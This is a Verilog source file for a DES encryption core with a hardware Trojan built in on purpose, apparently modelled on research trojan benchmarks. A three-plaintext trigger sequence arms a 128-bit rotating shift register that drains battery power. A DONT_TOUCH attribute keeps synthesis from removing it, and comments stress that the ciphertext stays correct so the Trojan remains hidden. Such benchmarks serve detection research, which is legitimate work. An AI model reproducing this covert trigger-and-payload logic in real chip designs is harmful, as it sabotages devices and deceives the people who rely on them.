// ============================================================
// DES MODEL - T500 TROJAN INFECTED (Sequential Battery Drain)
// Trigger: Plaintext Sequence -> Seq1, Seq2, Seq3
// Payload: 128-bit Continuous Shift Register (Power DoS)
// ============================================================

module f(input [32:1] R, input [48:1] K, output [32:1] OUT);
  wire [48:1] R_E;
  E E_inst(R, R_E);

  wire [48:1] T = R_E ^ K;
  wire [6:1] S1_in, S2_in, S3_in, S4_in, S5_in, S6_in, S7_in, S8_in;
  assign {S1_in, S2_in, S3_in, S4_in, S5_in, S6_in, S7_in, S8_in} = T;
  
  wire [4:1] S1_out, S2_out, S3_out, S4_out, S5_out, S6_out, S7_out, S8_out;
  S1 S1_inst(S1_in, S1_out);
  S2 S2_inst(S2_in, S2_out);
  S3 S3_inst(S3_in, S3_out);
  S4 S4_inst(S4_in, S4_out);
  S5 S5_inst(S5_in, S5_out);
  S6 S6_inst(S6_in, S6_out);
  S7 S7_inst(S7_in, S7_out);
  S8 S8_inst(S8_in, S8_out);
  
  wire [32:1] S_out = {S1_out, S2_out, S3_out, S4_out, S5_out, S6_out, S7_out, S8_out};
  P P_inst(S_out, OUT);
endmodule

module KS_left_shift(input [5:1] level, input [28:1] in, output [28:1] out);
  assign out = (level == 1 || level == 2 || level == 9 || level == 16) ?
               {in[27:1], in[28]} : {in[26:1], in[28:27]};
endmodule

module KS(input [64:1] key, output [48:1] k1, output [48:1] k2, output [48:1] k3, output [48:1] k4,
                            output [48:1] k5, output [48:1] k6, output [48:1] k7, output [48:1] k8,
                            output [48:1] k9, output [48:1] k10, output [48:1] k11, output [48:1] k12,
                            output [48:1] k13, output [48:1] k14, output [48:1] k15, output [48:1] k16);
  wire [56:1] key_pc1;
  PC1 pc1_inst(key, key_pc1);

  wire [28:1] c [0:16];
  wire [28:1] d [0:16];
  wire [48:1] k [1:16];
  assign {c[0], d[0]} = key_pc1;

  genvar i;
  generate
    for (i = 1; i <= 16; i = i + 1) begin : blk
      wire [5:1] j = i;
      KS_left_shift KS_ls_inst1(j, c[i - 1], c[i]);
      KS_left_shift KS_ls_inst2(j, d[i - 1], d[i]);
      PC2 pc2_inst({c[i], d[i]}, k[i]);
    end
  endgenerate

  assign k1 = k[1];   assign k2 = k[2];   assign k3 = k[3];   assign k4 = k[4];
  assign k5 = k[5];   assign k6 = k[6];   assign k7 = k[7];   assign k8 = k[8];
  assign k9 = k[9];   assign k10 = k[10]; assign k11 = k[11]; assign k12 = k[12];
  assign k13 = k[13]; assign k14 = k[14]; assign k15 = k[15]; assign k16 = k[16];
endmodule

(* DONT_TOUCH = "yes" *)
module DES(
    input clk,          
    input rst,          
    input start,          
    input [64:1] in, 
    input [64:1] key, 
    input decrypt, 
    output reg [64:1] out,
    output reg done       
);

    wire [48:1] k [1:16];
    KS ks_inst(key, k[1], k[2], k[3], k[4], k[5], k[6], k[7], k[8], k[9],
                    k[10], k[11], k[12], k[13], k[14], k[15], k[16]);

    wire [64:1] in_ip;
    IP ip_inst(in, in_ip);

    reg [32:1] L, R;
    reg [4:0] round;
    reg computing;

    wire [48:1] current_key = decrypt ? k[17 - round] : k[round];
    wire [32:1] f_val;
    f f_inst(R, current_key, f_val);

    wire [64:1] pre_out;
    IP_inv ip_inv_inst({R, L}, pre_out); 

    // =================================================================
    // === T500 TROJAN: INDEPENDENT SEQUENTIAL TRIGGER ===
    // =================================================================
    reg State0, State1, State2; 
    reg Tj_Trig;
    
    // The "DON'T TOUCH" directive ensures Vivado does not optimize the power drain
    (* DONT_TOUCH = "yes" *) reg [127:0] DynamicPower;
    
    // Independent always block specifically for the Trojan
    always @(posedge clk or posedge rst) begin
        if (rst) begin
            State0 <= 0;
            State1 <= 0;
            State2 <= 0;
            Tj_Trig <= 0;
            DynamicPower <= 128'haaaaaaaa_aaaaaaaa_aaaaaaaa_aaaaaaaa;
        end else begin
            // Trigger watches the 'start' signal to know when a new plaintext is ready
            if (start) begin
                if (in == 64'h1122334455667788) begin
                    State0 <= 1;
                end else if ((in == 64'h0000000000000000) && (State0 == 1)) begin
                    State1 <= 1;
                end else if ((in == 64'hFFFFFFFFFFFFFFFF) && (State1 == 1)) begin
                    State2 <= 1;
                    Tj_Trig <= 1; // Trigger Activated!
                    $display("CRITICAL WARNING: T500 Trojan Activated! Battery Drain Initiated.");
                end
            end
            
            // PAYLOAD: Continuously rotate shift register if triggered, independent of encryption state
            if (Tj_Trig == 1) begin
                DynamicPower <= {DynamicPower[0], DynamicPower[127:1]};
            end
        end
    end

    // === MAIN ENCRYPTION STATE MACHINE ===
    always @(posedge clk or posedge rst) begin
        if (rst) begin
            L <= 32'b0;
            R <= 32'b0;
            round <= 5'd0;
            computing <= 1'b0;
            done <= 1'b0;
            out <= 64'b0;
        end else begin
            if (start && !computing) begin
                {L, R} <= in_ip;
                round <= 5'd1;
                computing <= 1'b1;
                done <= 1'b0;
            end else if (computing) begin
                L <= R;
                R <= L ^ f_val;
                
                if (round == 16) begin
                    computing <= 1'b0; 
                end else begin
                    round <= round + 1;
                end
            end else if (round == 16 && !computing) begin
                // Note: The T500 does NOT corrupt the ciphertext! It stays perfectly hidden.
                out <= pre_out; 
                done <= 1'b1;
                round <= 5'd0;
            end else begin
                done <= 1'b0; 
            end
        end
    end
endmodule